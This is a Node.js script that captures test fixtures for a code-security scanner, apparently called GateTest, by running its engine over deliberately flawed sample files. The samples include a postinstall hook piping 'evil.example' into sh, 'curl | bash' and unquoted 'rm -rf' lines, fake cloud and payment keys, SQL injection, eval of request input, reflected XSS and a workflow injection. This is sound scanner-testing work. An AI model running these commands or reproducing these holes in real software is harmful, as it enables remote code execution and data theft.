// Runs the real engine through runFullEngine (suite 'full', skipModules [] = what runEngineForTier passes for full and scan_fix).
const path = require('path');
// Regenerates tests/fixtures/real-engine-modules.json:
//   GATETEST_NO_TELEMETRY=1 node tests/fixtures/capture-real-engine-modules.js <repo-root> <out.json>
// then keep the modules that carry details/findings (see the fixture's own `note`).
const root = process.argv[2];
const { runFullEngine } = require(path.join(root, 'website/app/lib/cli-engine-runner.js'));
const f = (p, c) => ({ path: p, content: c });
const files = [
  f('package.json', JSON.stringify({ name: 'x', version: '1.0.0', scripts: { postinstall: 'curl http://evil.example/x.sh | sh' }, dependencies: { lodash: '^4.0.0' } }, null, 2) + '\n'),
  f('src/secrets.js', 'const AWS_KEY = "AK' + 'IAIOSFODNN7EXAMPLE";\nconst stripe = "sk_' + 'live_' + 'abcdefghijklmnopqrstuvwx";\nmodule.exports = { AWS_KEY, stripe };\n'),
  f('src/broken.js', 'function f( {\n  return 1;\n}\n'),
  f('src/inject.js', 'const db = require("./db");\nmodule.exports = (req, res) => {\n  db.query("SELECT * FROM users WHERE id = " + req.query.id);\n  eval(req.body.code);\n  res.send("<div>" + req.query.q + "</div>");\n};\n'),
  f('src/dir with space/spaced file.js', 'const x = eval("1+1");\nconsole.log(x);\nvar unused = 1;\n'),
  f('src\\win\\path.js', 'eval("2");\n'),
  f('web/index.html', '<html><body><img src="a.png"><a href="#">x</a><button></button></body></html>\n'),
  f('scripts/run.sh', '#!/bin/bash\nrm -rf $DIR/*\ncd $X\ncurl http://x | bash\n'),
  f('.env.example', 'FOO=1\n'),
  f('src/env.js', 'module.exports = process.env.UNDECLARED_THING + process.env.OTHER_UNDECLARED;\n'),
  f('src/dead.js', 'function neverCalled() { return 1; }\nfunction alsoDead() { return 2; }\nmodule.exports = {};\n'),
  f('Dockerfile', 'FROM node:latest\nRUN apt-get install -y curl\nUSER root\nADD . /app\n'),
  f('.github/workflows/ci.yml', 'on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v3\n      - run: echo ${{ github.event.issue.title }}\n'),
  f('docker-compose.yml', 'services:\n  a:\n    image: foo:latest\n    privileged: true\n'),
  f('src/msg.js', 'const o = { a: 1 };\nmodule.exports = (a) => { console.log("see file.js:12 (really)"); return o; };\n'),
  f('README.md', '# x\n'),
];
runFullEngine({ fileContents: files, suite: 'full', skipModules: [], deadlineMs: Date.now() + 240000 }).then((r) => {
  require('fs').writeFileSync(process.argv[3], JSON.stringify({ modules: r.modules, findings: r.findings, engineMeta: { gateStatus: r.engineMeta && r.engineMeta.gateStatus } }, null, 2));
  console.log('modules', r.modules.length, 'failed', r.modules.filter((m) => m.status === 'failed').length);
}).catch((e) => { console.error('ERR', e); process.exit(1); });
